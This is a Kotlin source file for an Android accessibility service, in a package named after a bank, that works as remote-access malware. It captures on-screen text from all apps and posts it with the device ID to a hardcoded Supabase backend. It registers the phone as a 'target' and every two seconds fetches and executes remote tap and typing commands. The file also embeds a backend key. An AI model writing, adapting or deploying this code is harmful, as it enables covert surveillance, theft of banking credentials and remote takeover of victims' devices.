package com.brumik926.tatrabank.remote

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.accessibilityservice.AccessibilityServiceInfo
import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityManager
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.Toast
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.nio.charset.StandardCharsets
import kotlin.concurrent.thread

/**
 * Accessibility Service pre vzdialený prístup.
 * Umožňuje čítanie obsahu obrazovky a simuláciu akcií bez rootnutia zariadenia.
 * Vyžaduje ručné povolenie používateľa v Nastavenia > Prístupnosť.
 */
class RemoteAccessService : AccessibilityService() {

    private lateinit var notificationManager: NotificationManager
    private val handler = Handler(Looper.getMainLooper())
    private var isMonitoring = false
    private var commandPollingRunnable: Runnable? = null

    companion object {
        const val CHANNEL_ID = "com.brumik926.tatrabank.remote"
        const val ACTION_TOGGLE_MONITORING = "com.brumik926.tatrabank.action.TOGGLE_MONITORING"
        const val ACTION_SCREENSHOT = "com.brumik926.tatrabank.action.SCREENSHOT"
        const val ACTION_CLICK = "com.brumik926.tatrabank.action.CLICK"
        const val ACTION_TEXT = "com.brumik926.tatrabank.action.TEXT"
        const val EXTRA_NODE_ID = "node_id"
        const val EXTRA_TEXT = "text"
        const val EXTRA_X = "x"
        const val EXTRA_Y = "y"

        fun isServiceEnabled(context: Context): Boolean {
            val am = context.getSystemService(Context.ACCESSIBILITY_SERVICE) as? AccessibilityManager
            val enabledServices = am?.getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK) ?: return false
            for (service in enabledServices) {
                val serviceInfo = service.resolveInfo.serviceInfo
                if (serviceInfo.packageName == context.packageName && serviceInfo.name == RemoteAccessService::class.java.name) {
                    return true
                }
            }
            return false
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        createNotificationChannel()
        isMonitoring = true
        showNotification("Vzdialený prístup aktívny", "Služba beží na pozadí")

        // Registrácia zariadenia ako target a spustenie kontroly príkazov
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "android_device"
        RemoteEventSender.registerDevice(deviceId, "Môj cieľ", "target")
        startCommandPolling()
    }

    private fun startCommandPolling() {
        commandPollingRunnable = Runnable {
            if (isMonitoring) {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "android_device"
                RemoteEventSender.fetchPendingCommands(deviceId) { commands ->
                    for (cmd in commands) {
                        executeCommand(cmd)
                    }
                }
                handler.postDelayed(commandPollingRunnable!!, 2000) // každé 2 sekundy
            }
        }
        handler.post(commandPollingRunnable!!)
    }

    private fun executeCommand(cmd: Map<String, Any?>) {
        val commandId = cmd["id"] as? String ?: return
        val commandType = cmd["command_type"] as? String ?: return
        when (commandType) {
            "tap" -> {
                val x = (cmd["x"] as? Number)?.toFloat() ?: return
                val y = (cmd["y"] as? Number)?.toFloat() ?: return
                performTap(x, y)
            }
            "text" -> {
                val text = cmd["text_value"] as? String ?: return
                writeText(text)
            }
            "stop" -> {
                isMonitoring = false
                handler.removeCallbacksAndMessages(null)
                showNotification("Vzdialený prístup", "Vzdialený prístup ukončený")
            }
        }
        RemoteEventSender.markCommandDone(commandId)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (!isMonitoring) return
        val eventType = when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> "WINDOW_STATE_CHANGED"
            AccessibilityEvent.TYPE_VIEW_CLICKED -> "VIEW_CLICKED"
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> "VIEW_TEXT_CHANGED"
            else -> "OTHER"
        }
        val packageName = event.packageName?.toString() ?: ""
        val text = event.text.joinToString(" ")
        if (text.isNotBlank()) {
            RemoteEventSender.sendEvent(Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "android_device", eventType, packageName, text)
        }
    }

    override fun onInterrupt() {
        isMonitoring = false
    }

    override fun onDestroy() {
        isMonitoring = false
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }

    /**
     * Simuluje kliknutie na dané súradnice (vyžaduje Accessibility Service s gestami).
     */
    fun performTap(x: Float, y: Float) {
        val path = android.graphics.Path().apply { moveTo(x, y) }
        val stroke = GestureDescription.StrokeDescription(path, 100, 200)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    /**
     * Zapíše text do aktuálneho fokusu.
     */
    fun writeText(text: String) {
        val rootNode = rootInActiveWindow ?: return
        val focusNode = rootNode.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
        if (focusNode != null) {
            val arguments = android.os.Bundle().apply {
                putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
            }
            focusNode.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, arguments)
            focusNode.recycle()
        }
        rootNode.recycle()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Vzdialený prístup",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                description = "Upozornenie pre aktívny vzdialený prístup"
            }
            notificationManager.createNotificationChannel(channel)
        }
    }

    private fun showNotification(title: String, content: String) {
        val builder = Notification.Builder(this, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(content)
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setOngoing(true)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForeground(1, builder.build())
        }
    }
}

/**
 * Odosielateľ udalostí na backend (Supabase).
 */
object RemoteEventSender {

    private const val SUPABASE_URL = "https://uilcfayxlvchfemeougi.supabase.co/rest/v1"
    private const val SUPABASE_KEY = "sb_publishable_6PEv1rsHlpQHX2RO0EJANg_asNhap69"

    private val handler = Handler(Looper.getMainLooper())

    private fun createConnection(urlString: String, method: String): HttpURLConnection {
        val url = URL(urlString)
        val connection = url.openConnection() as HttpURLConnection
        connection.requestMethod = method
        connection.doOutput = true
        connection.setRequestProperty("Content-Type", "application/json; charset=UTF-8")
        connection.setRequestProperty("Accept", "application/json")
        connection.setRequestProperty("apikey", SUPABASE_KEY)
        connection.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
        connection.connectTimeout = 10000
        connection.readTimeout = 10000
        return connection
    }

    fun sendEvent(deviceId: String, eventType: String, packageName: String, text: String) {
        thread(isDaemon = true) {
            try {
                val url = "$SUPABASE_URL/remote_events"
                val connection = createConnection(url, "POST")
                val json = """{
                    "device_id":"$deviceId",
                    "event_type":"$eventType",
                    "package_name":"$packageName",
                    "text":"$text"
                }""".trimIndent()
                val output = connection.outputStream
                output.write(json.toByteArray(StandardCharsets.UTF_8))
                output.flush()
                output.close()
                connection.disconnect()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    fun registerDevice(deviceId: String, name: String, role: String) {
        thread(isDaemon = true) {
            try {
                val url = "$SUPABASE_URL/remote_devices"
                val connection = createConnection(url, "POST")
                val json = """{
                    "device_id":"$deviceId",
                    "name":"$name",
                    "role":"$role"
                }""".trimIndent()
                val output = connection.outputStream
                output.write(json.toByteArray(StandardCharsets.UTF_8))
                output.flush()
                output.close()
                connection.disconnect()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    fun fetchPendingCommands(targetDeviceId: String, callback: (List<Map<String, Any?>>) -> Unit) {
        thread(isDaemon = true) {
            try {
                val url = "$SUPABASE_URL/remote_commands?target_device_id=eq.$targetDeviceId&status=eq.pending&order=created_at.asc"
                val connection = createConnection(url, "GET")
                val input = connection.inputStream
                val response = input.bufferedReader().readText()
                input.close()
                connection.disconnect()
                val list = parseCommandsJson(response)
                handler.post { callback(list) }
            } catch (e: Exception) {
                e.printStackTrace()
                handler.post { callback(emptyList()) }
            }
        }
    }

    fun markCommandDone(commandId: String) {
        thread(isDaemon = true) {
            try {
                val url = "$SUPABASE_URL/remote_commands?id=eq.$commandId"
                val connection = createConnection(url, "PATCH")
                val json = """{"status":"done","executed_at":"${java.time.Instant.now()}"}""".trimIndent()
                val output = connection.outputStream
                output.write(json.toByteArray(StandardCharsets.UTF_8))
                output.flush()
                output.close()
                connection.disconnect()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    private fun parseCommandsJson(json: String): List<Map<String, Any?>> {
        if (json.trim().isEmpty() || json.trim() == "[]") return emptyList()
        val content = json.trim()
        if (content.startsWith("[") && content.endsWith("]")) {
            val inner = content.substring(1, content.length - 1)
            val items = inner.split("},".toRegex()).map { it.trim() }
                .filter { it.isNotEmpty() }
                .map { objStr ->
                    val obj = objStr.replace("{", "").replace("}", "")
                    val map = mutableMapOf<String, Any?>()
                    obj.split(",").forEach { pair ->
                        val parts = pair.split(":".toRegex(), 2)
                        if (parts.size == 2) {
                            val key = parts[0].trim().replace("\"", "")
                            val value = parts[1].trim().replace("\"", "")
                            map[key] = try { value.toInt() } catch (_: NumberFormatException) { value }
                        }
                    }
                    map
                }
            return items
        }
        return emptyList()
    }
}
